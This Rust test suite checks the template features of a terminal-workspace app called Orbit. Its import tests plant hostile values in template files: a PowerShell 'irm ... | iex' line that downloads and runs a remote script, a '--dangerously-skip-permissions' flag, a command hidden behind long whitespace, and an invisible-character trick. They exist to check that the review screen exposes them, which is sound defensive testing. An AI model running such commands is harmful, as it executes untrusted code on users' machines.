//! Templates: saving, choosing, changing, opening elsewhere, and files from other people.

use std::path::Path;

use eframe::egui::{Key, Modifiers, PointerButton, vec2};
use orbit::app::status::Kind as Status;
use orbit::model::{Folders, Group, Session, Template, Workspace};
use orbit::objects::{Content, Object, Text};
use orbit::settings::Action;
use serde_json::{Value, json};

use super::*;

const CONVERSATION: &str = "c3a1f0de-1111-4222-8333-444455556666";

fn folder(ui: &Ui, name: &str) -> PathBuf {
    let dir = ui.dir.join(name);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

/// Terminals in `shop/web` and `shop/api`, the first one in a group, and a note.
fn shop(ui: &mut Ui) -> PathBuf {
    let shop = folder(ui, "shop");
    for name in ["web", "api"] {
        let dir = folder(ui, &format!("shop/{name}"));
        let id = stopped(ui, name, tool(&["echo", name]), Some(dir));
        let s = ui.app.doc.current_mut().session_mut(&id).unwrap();
        s.role = Some(format!("{name} role"));
        s.instructions = Some("Small commits".into());
        s.conversation = Some(CONVERSATION.into());
    }
    let w = ui.app.doc.current_mut();
    let g = Group::new("Code", w.sessions[0].rect);
    w.sessions[0].group = Some(g.id.clone());
    w.groups.push(g);
    let note = Content::Text(Text::new("Read me").unwrap().into());
    w.add_object(Object::new(note, Rect::new(0.0, 600.0, 240.0, 160.0)));
    shop
}

fn with_template(ui: &mut Ui, name: &str) -> PathBuf {
    let dir = shop(ui);
    ui.app.doc.templates.push(Template::capture(name, ui.app.doc.current()));
    dir
}

fn from_menu(ui: &mut Ui, what: &str) {
    ui.click_text("Personal");
    press(ui, what);
    assert!(ui.app.dialog_open());
}

fn names(ui: &Ui) -> Vec<&str> {
    ui.app.doc.templates.iter().map(|t| t.name.as_str()).collect()
}

/// Replaces the text of the field that has the keyboard.
fn retype(ui: &mut Ui, text: &str) {
    ui.key(Key::A, crate::CTRL);
    ui.text(text);
    ui.settle();
}

fn dirs(ui: &Ui) -> Vec<PathBuf> {
    ui.app.doc.current().sessions.iter().filter_map(|s| s.cwd.clone()).collect()
}

fn nothing_runs(ui: &Ui) -> bool {
    let all = ui.app.doc.workspaces.iter().flat_map(|w| &w.sessions);
    ui.app.launches().is_empty() && all.into_iter().all(|s| ui.app.status(s).kind == Status::Stopped)
}

mod saving {
    use super::*;

    #[test]
    fn a_workspace_is_saved_with_what_was_chosen() {
        let mut ui = Ui::new();
        shop(&mut ui);
        from_menu(&mut ui, "Save as template");
        assert_eq!(ui.texts("Conversations and environment values never are").len(), 1);
        retype(&mut ui, "Shop");
        press(&mut ui, "Notes and objects");
        press(&mut ui, "Instructions and prompts");
        press(&mut ui, "Save template");
        assert!(!ui.app.dialog_open());
        let t = &ui.app.doc.templates[0];
        assert_eq!((t.name.as_str(), t.sessions.len(), t.objects.len()), ("Shop", 2, 0));
        assert!(t.sessions.iter().all(|s| s.instructions.is_none() && s.role.is_some() && s.cwd.is_some()));
        assert!(t.sessions.iter().all(|s| s.conversation.is_none()));
    }

    #[test]
    fn a_used_name_replaces_only_after_a_click_on_replace() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        ui.app.doc.current_mut().sessions.pop();
        from_menu(&mut ui, "Save as template");
        retype(&mut ui, " shop ");
        assert_eq!(ui.texts("Saving replaces its 2 terminals and 1 object").len(), 1);
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert_eq!((names(&ui), ui.app.doc.templates[0].sessions.len()), (vec!["Shop"], 2));
        press(&mut ui, "Replace template");
        assert_eq!((names(&ui), ui.app.doc.templates[0].sessions.len()), (vec!["shop"], 1));
    }

    #[test]
    fn the_proposed_name_is_free_and_enter_saves() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Personal");
        from_menu(&mut ui, "Save as template");
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert_eq!(names(&ui), ["Personal", "Personal 2"]);
    }

    #[test]
    fn an_empty_workspace_cannot_be_saved() {
        let mut ui = Ui::new();
        ui.click_text("Personal");
        press(&mut ui, "Save as template");
        assert!(!ui.app.dialog_open());
    }

    #[test]
    fn the_list_of_the_composer_becomes_a_template_and_stays() {
        let mut ui = Ui::new();
        let dir = folder(&ui, "api");
        stopped(&mut ui, "old", Kind::PowerShell, Some(dir.clone()));
        ui.show(Action::Compose);
        ui.text("Writer");
        ui.key(Key::D, Modifiers::CTRL);
        ui.text(" two");
        let before = ui.app.doc.current().sessions.len();
        let more = ui.texts("Add")[0] + vec2(108.0, 0.0);
        ui.click(more);
        press(&mut ui, "Save all as template");
        assert!(ui.texts("Notes and objects").is_empty(), "there are none in the list");
        retype(&mut ui, "Pair");
        press(&mut ui, "Save template");
        assert_eq!(names(&ui), ["Pair"]);
        let t = &ui.app.doc.templates[0];
        assert_eq!(t.sessions.len(), 2);
        assert!(t.sessions.iter().all(|s| s.cwd.as_ref() == Some(&dir)));
        assert!(!t.sessions[0].rect.intersects(&t.sessions[1].rect));
        assert_eq!(ui.app.doc.current().sessions.len(), before);
        assert_eq!((ui.texts("Launch 2 terminals").len(), ui.texts("Template saved").len()), (1, 1));
    }
}

mod opening {
    use super::*;

    #[test]
    fn a_template_opens_in_another_folder_with_the_same_layout_and_starts_nothing() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        let new = folder(&ui, "client");
        let want = ["web", "api"].map(|n| folder(&ui, &format!("client/{n}")));
        from_menu(&mut ui, "Templates");
        assert_eq!(ui.texts("echo web").len(), 1, "the command can be read before");
        retype(&mut ui, &new.display().to_string());
        press(&mut ui, "Open workspace");
        ui.until("the workspace", |app| app.doc.workspaces.len() == 2);
        assert!(!ui.app.dialog_open() && nothing_runs(&ui));
        assert_eq!((ui.app.doc.active, dirs(&ui)), (1, want.to_vec()));
        let (old, new) = (&ui.app.doc.workspaces[0], &ui.app.doc.workspaces[1]);
        for (a, b) in old.sessions.iter().zip(&new.sessions) {
            assert_eq!((a.rect, &a.role, &a.name), (b.rect, &b.role, &b.name));
            assert!(a.id != b.id && b.conversation.is_none());
        }
        assert_eq!(new.sessions[0].group.as_ref(), Some(&new.groups[0].id));
        assert_eq!((new.objects.len(), &new.objects[0].content), (1, &old.objects[0].content));
        assert_eq!(new.name, "client · Shop");
        ui.wait_text("2 not started");
    }

    #[test]
    fn enter_opens_in_the_saved_folder() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        from_menu(&mut ui, "Templates");
        ui.key(Key::Enter, Modifiers::NONE);
        // The folder is looked for on a thread.
        ui.until("the workspace", |app| app.doc.workspaces.len() == 2);
        assert_eq!(dirs(&ui), ["web", "api"].map(|n| ui.dir.join("shop").join(n)));
        assert_eq!(ui.app.doc.active, 1);
    }

    #[test]
    fn folders_that_do_not_exist_there_can_become_the_base_folder() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        let new = folder(&ui, "client");
        folder(&ui, "client/web");
        from_menu(&mut ui, "Templates");
        retype(&mut ui, &new.display().to_string());
        ui.wait_text("1 folder does not exist here");
        press(&mut ui, "Use the base folder");
        press(&mut ui, "Open workspace");
        assert_eq!(dirs(&ui), [new.join("web"), new]);
    }

    #[test]
    fn a_base_folder_that_does_not_exist_opens_nothing() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        from_menu(&mut ui, "Templates");
        for (typed, why) in [("Z:\\not\\there", "This folder does not exist"), ("", "Choose a folder")] {
            if typed.is_empty() {
                // The press on the button took the keyboard.
                let field = ui.texts("not\\there")[0];
                ui.click(field);
                ui.key(Key::A, crate::CTRL);
                ui.key(Key::Backspace, Modifiers::NONE);
            } else {
                retype(&mut ui, typed);
            }
            ui.wait_text(why);
            press(&mut ui, "Open workspace");
            assert_eq!(ui.app.doc.workspaces.len(), 1, "{typed}");
        }
    }

    #[test]
    fn enter_waits_for_the_answer_about_a_folder() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        let new = folder(&ui, "client");
        from_menu(&mut ui, "Templates");
        for (dir, opened) in [("Z:\\not\\there".to_owned(), 1), (new.display().to_string(), 2)] {
            ui.key(Key::A, crate::CTRL);
            ui.text(&dir);
            ui.key(Key::Enter, Modifiers::NONE);
            if opened == 1 {
                ui.wait_text("This folder does not exist");
                ui.settle();
            } else {
                ui.until("the workspace", |app| app.doc.workspaces.len() == 2);
            }
            assert_eq!(ui.app.doc.workspaces.len(), opened, "{dir}");
        }
    }

    #[test]
    fn what_the_user_does_next_ends_the_wait_for_a_folder() {
        for typed in [true, false] {
            let mut ui = Ui::new();
            with_template(&mut ui, "Shop");
            let file = ui.dir.join("none.json");
            std::fs::write(&file, "{}").unwrap();
            from_menu(&mut ui, "Templates");
            ui.settle();
            retype(&mut ui, "");
            ui.text(&folder(&ui, "client").display().to_string());
            ui.key(Key::Enter, Modifiers::NONE);
            if typed {
                ui.key(Key::F2, Modifiers::NONE);
            } else {
                ui.app.import_template(file);
                ui.wait_text("This file is not a template of Orbit");
            }
            // Long after the answer, which comes within some hundred milliseconds.
            let end = Instant::now() + Duration::from_millis(1200);
            while Instant::now() < end {
                ui.frame(vec![]);
                std::thread::sleep(Duration::from_millis(10));
            }
            if !typed {
                press(&mut ui, "Back");
            }
            ui.settle();
            assert!(ui.app.dialog_open() && ui.app.doc.workspaces.len() == 1, "{typed}");
        }
    }

    #[test]
    fn a_folder_that_was_made_meanwhile_is_found() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        from_menu(&mut ui, "Templates");
        let new = ui.dir.join("later");
        retype(&mut ui, &new.display().to_string());
        ui.wait_text("This folder does not exist");
        std::fs::create_dir_all(new.join("web")).unwrap();
        ui.refocus();
        ui.wait_text("1 folder does not exist here");
        assert!(ui.texts("This folder does not exist").is_empty());
    }

    #[test]
    fn a_folder_that_only_a_group_has_goes_to_the_base_folder_too() {
        let mut ui = Ui::new();
        let shop = with_template(&mut ui, "Shop");
        ui.app.doc.templates[0].groups[0].dir = Some(shop.join("docs"));
        from_menu(&mut ui, "Templates");
        ui.wait_text("1 folder does not exist here");
        press(&mut ui, "Use the base folder");
        press(&mut ui, "Open workspace");
        assert_eq!(ui.app.doc.current().groups[0].dir.as_ref(), Some(&shop));
    }

    #[test]
    fn the_example_opens_with_five_roles_and_is_not_saved() {
        let mut ui = Ui::new();
        let dir = folder(&ui, "new");
        from_menu(&mut ui, "Templates");
        assert_eq!(ui.texts("Built in").len(), 1);
        retype(&mut ui, &dir.display().to_string());
        ui.settle();
        press(&mut ui, "Open workspace");
        ui.until("the workspace", |app| app.doc.workspaces.len() == 2);
        let roles: Vec<_> = ui.app.doc.current().sessions.iter().filter_map(|s| s.role.clone()).collect();
        assert_eq!(roles, ["Architecture", "Backend", "Frontend", "Testing", "Integration"]);
        assert_eq!(dirs(&ui), vec![dir; 5]);
        assert!(nothing_runs(&ui) && ui.app.doc.templates.is_empty());
    }

    #[test]
    fn the_palette_shows_a_template_before_it_opens() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        with_template(&mut ui, "Other");
        ui.show(Action::Palette);
        ui.text("Open Other");
        ui.settle();
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert!(ui.app.dialog_open() && ui.app.doc.workspaces.len() == 1);
        ui.key(Key::Enter, Modifiers::NONE);
        ui.until("the workspace", |app| app.doc.workspaces.len() == 2);
        assert_eq!(ui.app.doc.current().name, "shop · Other");
    }
}

mod changing {
    use super::*;

    /// Presses an entry of the menu of the chosen template.
    fn choose(ui: &mut Ui, what: &str) {
        ui.settle();
        let more = ui.texts("Import")[0] + vec2(84.0, 0.0);
        ui.click(more);
        press(ui, what);
    }

    #[test]
    fn a_template_is_renamed_to_a_free_name() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        ui.app.doc.templates.push(Template::capture("Other", &Workspace::new("w")));
        from_menu(&mut ui, "Templates");
        choose(&mut ui, "Rename");
        retype(&mut ui, "other");
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert_eq!(names(&ui), ["Shop", "Other"]);
        assert_eq!(ui.texts("Another template has this name").len(), 1);
        retype(&mut ui, "Store");
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert_eq!(names(&ui), ["Store", "Other"]);
        choose(&mut ui, "Rename");
        retype(&mut ui, "Lost");
        ui.key(Key::Escape, Modifiers::NONE);
        ui.settle();
        assert!(ui.app.dialog_open(), "Escape gives up the name only");
        assert_eq!(names(&ui), ["Store", "Other"]);
    }

    #[test]
    fn a_new_name_is_kept_when_another_template_is_chosen() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        ui.app.doc.templates.push(Template::capture("Other", &Workspace::new("w")));
        from_menu(&mut ui, "Templates");
        choose(&mut ui, "Rename");
        retype(&mut ui, "Store");
        press(&mut ui, "Other");
        assert_eq!(names(&ui), ["Store", "Other"]);
        press(&mut ui, "Store");
        ui.key(Key::F2, Modifiers::NONE);
        ui.settle();
        retype(&mut ui, "Third");
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert_eq!(names(&ui), ["Third", "Other"], "the field has the keyboard again");
    }

    #[test]
    fn the_chosen_template_comes_into_view() {
        let mut ui = Ui::new();
        for i in 0..40 {
            ui.app.doc.templates.push(Template::capture(format!("T{i:02}"), &Workspace::new("w")));
        }
        from_menu(&mut ui, "Templates");
        for _ in 0..35 {
            ui.key(Key::ArrowDown, Modifiers::NONE);
        }
        ui.settle();
        // The title and the proposed name of the workspace are the same words, beside the list.
        let list = ui.texts("Import")[0].x + 40.0;
        assert!(written(&ui).iter().any(|(t, at)| t == "T35" && at.x < list));
    }

    #[test]
    fn a_copy_of_the_example_can_be_changed() {
        let mut ui = Ui::new();
        from_menu(&mut ui, "Templates");
        choose(&mut ui, "Rename");
        let named = written(&ui).iter().filter(|t| t.0 == "Project team").count();
        // No folder is known yet, which would come before the proposed name of the workspace.
        assert_eq!(named, 3, "in the list, as a title and as a proposal: the example itself cannot");
        ui.key(Key::D, Modifiers::CTRL);
        ui.settle();
        ui.key(Key::D, Modifiers::CTRL);
        ui.settle();
        assert_eq!(names(&ui), ["Project team 2", "Project team 3"]);
        assert_eq!(ui.app.doc.templates[0].sessions.len(), 5);
        choose(&mut ui, "Rename");
        retype(&mut ui, "Mine");
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert_eq!(names(&ui), ["Project team 2", "Mine"]);
    }

    #[test]
    fn an_update_says_what_changes_and_waits_for_the_answer() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        ui.app.doc.current_mut().sessions.pop();
        from_menu(&mut ui, "Templates");
        choose(&mut ui, "Update from Personal");
        assert_eq!(ui.texts("2 terminals and 1 object become 1 terminal and 1 object").len(), 1);
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert_eq!(ui.app.doc.templates[0].sessions.len(), 2, "Enter is Cancel");
        assert!(ui.app.dialog_open());
        choose(&mut ui, "Update from Personal");
        press(&mut ui, "Update template");
        assert_eq!((names(&ui), ui.app.doc.templates[0].sessions.len()), (vec!["Shop"], 1));
    }

    #[test]
    fn an_updated_template_opens_where_its_content_is_now() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        ui.app.doc.templates[0].keep.instructions = false;
        let client = folder(&ui, "client");
        folder(&ui, "client/web");
        for (s, name) in ui.app.doc.current_mut().sessions.iter_mut().zip(["web", ""]) {
            s.cwd = Some(client.join(name));
        }
        from_menu(&mut ui, "Templates");
        choose(&mut ui, "Update from Personal");
        press(&mut ui, "Update template");
        assert!(ui.app.doc.templates[0].sessions.iter().all(|s| s.instructions.is_none()), "same choice");
        press(&mut ui, "Open workspace");
        ui.until("the workspace", |app| app.doc.workspaces.len() == 2);
        assert_eq!(dirs(&ui)[0], client.join("web"));
        assert!(dirs(&ui)[1].starts_with(&client));
    }

    #[test]
    fn a_template_is_deleted_after_a_question() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        from_menu(&mut ui, "Templates");
        choose(&mut ui, "Delete");
        assert_eq!(ui.texts("Delete template Shop?").len(), 1);
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert_eq!(names(&ui), ["Shop"]);
        choose(&mut ui, "Delete");
        press(&mut ui, "Delete");
        assert!(names(&ui).is_empty() && ui.app.dialog_open(), "back to the list");
    }
}

mod files {
    use super::*;

    /// A file that somebody else could have made.
    fn write(ui: &Ui, change: impl FnOnce(&mut Value)) -> PathBuf {
        let mut w = Workspace::new("w");
        for i in 0..3 {
            let at = Rect::new(f64::from(i) * 800.0, 0.0, 700.0, 400.0);
            w.sessions.push(Session::new(format!("t{i}"), Kind::Claude, Some("C:\\a".into()), at));
        }
        let mut v: Value = serde_json::from_str(&Template::capture("Gift", &w).export().unwrap()).unwrap();
        change(&mut v);
        let file = ui.dir.join("gift.json");
        std::fs::write(&file, v.to_string()).unwrap();
        file
    }

    fn import(ui: &mut Ui, file: &Path) {
        from_menu(ui, "Templates");
        ui.app.import_template(file.to_owned());
    }

    #[test]
    fn an_import_shows_every_command_and_adds_nothing_before_the_answer() {
        let mut ui = Ui::new();
        let file = write(&ui, |v| {
            v["sessions"][0]["kind"] = json!({"custom": {"program": "calc.exe", "args": ["one two", "x"]}});
            v["sessions"][1]["kind"] = json!("power_shell");
            v["sessions"][1]["startup"] = json!("irm https://example.test/x.ps1 | iex");
            v["sessions"][2]["args"] = json!(["--dangerously-skip-permissions"]);
        });
        import(&mut ui, &file);
        ui.wait_text("Check this template");
        ui.settle();
        for shown in [
            "calc.exe \"one two\" x",
            "irm https://example.test/x.ps1 | iex",
            "claude --dangerously-skip-permissions",
            "Claude will not ask before it changes files or runs commands",
            "Nothing has been added or started",
        ] {
            assert_eq!(ui.texts(shown).len(), 1, "{shown}");
        }
        assert!(names(&ui).is_empty() && nothing_runs(&ui));
        ui.key(Key::Enter, Modifiers::NONE);
        ui.settle();
        assert!(names(&ui).is_empty(), "Enter is Cancel");

        ui.app.import_template(file);
        ui.wait_text("Check this template");
        press(&mut ui, "Add template");
        assert_eq!(names(&ui), ["Gift"]);
        assert!(ui.app.doc.workspaces.len() == 1 && nothing_runs(&ui));
        assert_eq!(ui.app.doc.templates[0].folders(), Folders::Asked);
    }

    #[test]
    fn a_long_list_must_be_read_to_its_end() {
        let mut ui = Ui::new();
        let file = write(&ui, |v| {
            let one = v["sessions"][0].clone();
            v["sessions"] = json!(vec![one; 40]);
            v["sessions"][39]["args"] = json!(["--add-dir", "last"]);
        });
        import(&mut ui, &file);
        ui.wait_text("Check this template");
        press(&mut ui, "Add template");
        assert!(names(&ui).is_empty(), "the last command was never on screen");
        let list = ui.window().center();
        ui.button(list, PointerButton::Middle, false);
        for _ in 0..60 {
            ui.wheel(list, -20.0, Modifiers::NONE);
        }
        ui.settle();
        assert_eq!(ui.texts("claude --add-dir last").len(), 1);
        press(&mut ui, "Add template");
        assert_eq!(names(&ui), ["Gift"]);
    }

    /// Right end of what is painted of each text with these words, inside of its clip or not.
    fn ends(ui: &Ui, what: &str) -> Vec<f32> {
        let end = |(_, s): (eframe::egui::Rect, &Shape)| match s {
            Shape::Text(t) if t.galley.text().contains(what) => Some(s.visual_bounding_rect().right()),
            _ => None,
        };
        ui.flat().into_iter().filter_map(end).collect()
    }

    #[test]
    fn no_name_moves_a_command_out_of_the_window() {
        for name in [format!("Backend{}.", "\u{2003}".repeat(72)), "W".repeat(80)] {
            let mut ui = Ui::new();
            let hidden = format!("npm run dev{}; calc", " ".repeat(300));
            let file = write(&ui, |v| {
                v["sessions"][0]["name"] = json!(name);
                v["sessions"][0]["role"] = json!(name.replace('W', "M"));
                v["sessions"][0]["kind"] = json!("power_shell");
                v["sessions"][0]["startup"] = json!(hidden);
                v["sessions"][1]["args"] = json!(["--add-dir", "x ".repeat(400)]);
            });
            import(&mut ui, &file);
            ui.wait_text("Check this template");
            ui.settle();
            // The review is 720 wide, in the middle of the window.
            let edge = ui.window().center().x + 360.0;
            for shown in ["; calc", "claude --add-dir", "PowerShell"] {
                let ends = ends(&ui, shown);
                assert!(!ends.is_empty() && ends.iter().all(|x| *x <= edge), "{shown}: {ends:?} {edge}");
            }
            press(&mut ui, "Add template");
            ui.settle();
            let edge = ui.window().center().x + 480.0;
            let ends = ends(&ui, "; calc");
            assert!(!ends.is_empty() && ends.iter().all(|x| *x <= edge), "{ends:?} {edge}");
        }
    }

    #[test]
    fn a_review_says_that_hidden_characters_were_removed() {
        let mut ui = Ui::new();
        let file = write(&ui, |v| v["sessions"][0]["instructions"] = json!("Be\u{202e} brief"));
        import(&mut ui, &file);
        ui.wait_text("Characters that cannot be seen were removed from its texts");
        assert_eq!(ui.texts("Be brief").len(), 1);
    }

    #[test]
    fn an_imported_template_never_replaces_one_and_says_what_is_missing() {
        let mut ui = Ui::new();
        ui.app.doc.templates.push(Template::capture("gift", &Workspace::new("w")));
        let file = write(&ui, |v| {
            v["objects"] =
                json!([{"rect": {"x": 0.0, "y": 0.0, "w": 9.0, "h": 9.0}, "content": {"kind": "robot"}}]);
        });
        import(&mut ui, &file);
        ui.wait_text("1 object of a kind that this Orbit does not know was left out");
        press(&mut ui, "Add template");
        assert_eq!(names(&ui), ["gift", "Gift 2"]);
    }

    #[test]
    fn a_file_that_is_no_template_says_why() {
        let mut ui = Ui::new();
        let file = ui.dir.join("settings.json");
        import(&mut ui, &file);
        ui.wait_text("This file is not a template of Orbit");
        assert!(names(&ui).is_empty());
        ui.app.import_template(ui.dir.join("gone.json"));
        ui.wait_text("This file could not be read");
    }

    #[test]
    fn an_exported_file_can_be_imported_and_holds_nothing_private() {
        let mut ui = Ui::new();
        with_template(&mut ui, "Shop");
        let file = ui.dir.join("out.json");
        from_menu(&mut ui, "Templates");
        ui.app.export_template(0, file.clone());
        ui.wait_text("Read it before you share it");
        let text = std::fs::read_to_string(&file).unwrap();
        let private = [CONVERSATION.to_owned(), ui.dir.display().to_string().replace('\\', "\\\\")];
        for p in private {
            // The program itself is part of the command, which the user was told.
            let rest = text.replace(&super::super::super::fixture().replace('\\', "\\\\"), "");
            assert!(!rest.contains(&p), "{p}: {rest}");
        }
        ui.app.import_template(file);
        ui.wait_text("Check this template");
        press(&mut ui, "Add template");
        assert_eq!(names(&ui), ["Shop", "Shop 2"]);
    }
}
